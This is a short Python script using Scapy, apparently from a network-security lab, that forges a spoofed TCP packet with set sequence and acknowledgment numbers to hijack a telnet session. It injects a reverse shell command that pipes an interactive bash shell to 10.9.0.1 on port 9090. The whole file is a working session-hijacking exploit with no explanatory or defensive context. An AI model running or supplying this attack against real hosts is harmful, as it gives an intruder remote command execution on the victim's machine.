#!/usr/bin/env python3
from scapy.all import *

# Replace the placeholders with actual values
ip = IP(src="10.9.0.6", dst="10.9.0.5")
tcp = TCP(sport=34380, dport=23, flags="A", seq=3536453576, ack=821941028)
data = "/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1\n"  # Reverse shell command
pkt = ip/tcp/data
ls(pkt)
send(pkt, verbose=0)
